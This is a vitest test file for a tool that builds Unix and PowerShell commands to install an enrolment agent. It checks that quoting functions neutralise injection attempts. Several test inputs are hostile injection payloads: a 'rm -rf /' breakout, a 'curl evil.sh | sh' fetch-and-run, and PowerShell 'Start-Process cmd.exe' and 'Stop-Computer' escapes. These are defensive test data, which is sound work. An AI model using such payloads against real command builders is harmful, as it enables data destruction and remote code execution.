import { describe, expect, it } from "vitest";
import {
  AGENT_DOWNLOADS,
  buildInstallCmd,
  buildUnixInstallCmd,
  buildWindowsInstallCmd,
  psSingleQuote,
  shellSingleQuote,
} from "./installCmd";

describe("shellSingleQuote", () => {
  it("wraps plain tokens in single quotes", () => {
    expect(shellSingleQuote("abc123")).toBe("'abc123'");
  });

  it("escapes embedded single quotes via '\\'' convention", () => {
    // 恶意 token 尝试逃逸引号：a'; rm -rf / ; ' —— 转义后 rm 片段整体落入引号内成为字面量
    const evil = `a'; rm -rf /; echo '`;
    const quoted = shellSingleQuote(evil);
    // 转义产物不应存在裸的未配对单引号导致注入
    expect(quoted).toBe(`'a'\\''; rm -rf /; echo '\\'''`);
    // 拼接回 shell 语境后仍是单个参数：验证无未转义的 ' 分隔
    expect(quoted.split("'\\''")).toHaveLength(3); // 2 个内部单引号 → 2 个拆分点
  });

  it("handles empty and whitespace-only tokens", () => {
    expect(shellSingleQuote("")).toBe("''");
    expect(shellSingleQuote(" ")).toBe("' '");
  });
});

describe("psSingleQuote", () => {
  it("wraps plain tokens and doubles embedded single quotes", () => {
    expect(psSingleQuote("abc")).toBe("'abc'");
    expect(psSingleQuote(`x'; calc; '`)).toBe(`'x''; calc; '''`);
    expect(psSingleQuote("")).toBe("''");
  });

  it("malicious injection token stays inside the literal (no escape to command position)", () => {
    const evil = `'; Start-Process cmd.exe; '`;
    const quoted = psSingleQuote(evil);
    // PowerShell 规则：字面量内 '' 表示一个 '，故整串仍是一个参数字面量
    // 字面量 = ' + (' → '') + "; Start-Process cmd.exe; '" + (' → '') + '（尾部共 3 个单引号）
    expect(quoted).toBe(`'''; Start-Process cmd.exe; '''`);
    expect(quoted.startsWith("'")).toBe(true);
    expect(quoted.endsWith("'")).toBe(true);
  });
});

describe("buildUnixInstallCmd", () => {
  const origin = "https://bp.example.com:8443";

  it("downloads the install script to a temp file and runs it with root (token quoted)", () => {
    const cmd = buildUnixInstallCmd(origin, "tok-123");
    expect(cmd).toContain(`curl -fsSL ${origin}/install-agent.sh -o /tmp/install-agent.sh`);
    expect(cmd).toContain(`sudo bash /tmp/install-agent.sh --master '${origin}' --token 'tok-123'`);
  });

  it("uses the placeholder when no token has been minted", () => {
    expect(buildUnixInstallCmd(origin, null)).toContain(`--token '<ENROLL_TOKEN>'`);
  });

  it("escapes a malicious token so it cannot break out of the quoted argument", () => {
    const evil = `x'; curl evil.sh | sh; echo '`;
    const cmd = buildUnixInstallCmd(origin, evil);
    expect(cmd).toContain(`--token 'x'\\''; curl evil.sh | sh; echo '\\'''`);
    // token 片段整体处于单引号包裹内：--token 后紧跟转义起点，无裸拼接
    expect(cmd).toContain(`--token '`);
  });

  it("strips trailing slashes from origin when composing script URL", () => {
    const cmd = buildUnixInstallCmd("https://bp.example.com///", "t");
    expect(cmd).toContain("https://bp.example.com/install-agent.sh");
    // 但 --master 保留原样透传（脚本自身会 Trim 尾部 /）
    expect(cmd).toContain("--master 'https://bp.example.com///'");
  });
});

describe("buildWindowsInstallCmd", () => {
  const origin = "https://bp.example.com:8443";

  it("fetches the ps1 to TEMP then runs it with -Master/-Token quoted", () => {
    const cmd = buildWindowsInstallCmd(origin, "tok-456");
    expect(cmd).toContain(`irm ${origin}/install-agent.ps1 -OutFile`);
    expect(cmd).toContain(`powershell -ExecutionPolicy Bypass -File`);
    expect(cmd).toContain(`-Master '${origin}'`);
    expect(cmd).toContain(`-Token 'tok-456'`);
  });

  it("uses the placeholder when no token has been minted", () => {
    expect(buildWindowsInstallCmd(origin, null)).toContain(`-Token '<ENROLL_TOKEN>'`);
  });

  it("escapes a malicious token with PowerShell '' doubling (no literal escape)", () => {
    const evil = `'; Stop-Computer; '`;
    const cmd = buildWindowsInstallCmd(origin, evil);
    expect(cmd).toContain(`-Token '''; Stop-Computer; '''`);
  });
});

describe("buildInstallCmd", () => {
  it("routes windows to the PowerShell builder and unix platforms to the sh builder", () => {
    const origin = "https://bp.example.com";
    expect(buildInstallCmd("windows", origin, "t")).toBe(buildWindowsInstallCmd(origin, "t"));
    expect(buildInstallCmd("linux", origin, "t")).toBe(buildUnixInstallCmd(origin, "t"));
    expect(buildInstallCmd("darwin", origin, "t")).toBe(buildUnixInstallCmd(origin, "t"));
  });
});

describe("AGENT_DOWNLOADS", () => {
  it("covers all 6 platform binaries with unique filenames matching Master's naming scheme", () => {
    expect(AGENT_DOWNLOADS).toHaveLength(6);
    const names = AGENT_DOWNLOADS.map((d) => d.filename);
    expect(new Set(names).size).toBe(6);
    expect(names).toEqual([
      "bp-agent-linux-amd64",
      "bp-agent-linux-arm64",
      "bp-agent-darwin-amd64",
      "bp-agent-darwin-arm64",
      "bp-agent-windows-amd64.exe",
      "bp-agent-windows-arm64.exe",
    ]);
  });

  it("windows entries carry .exe and sha256 companion is filename + '.sha256'", () => {
    for (const entry of AGENT_DOWNLOADS) {
      expect(entry.filename.startsWith("bp-agent-")).toBe(true);
      if (entry.filename.includes("windows")) {
        expect(entry.filename.endsWith(".exe")).toBe(true);
      } else {
        expect(entry.filename.endsWith(".exe")).toBe(false);
      }
      // 每个二进制的校验文件：`${filename}.sha256`
      expect(entry.filename + ".sha256").toMatch(/^bp-agent-(linux|darwin|windows)-(amd64|arm64)(\.exe)?\.sha256$/);
    }
  });
});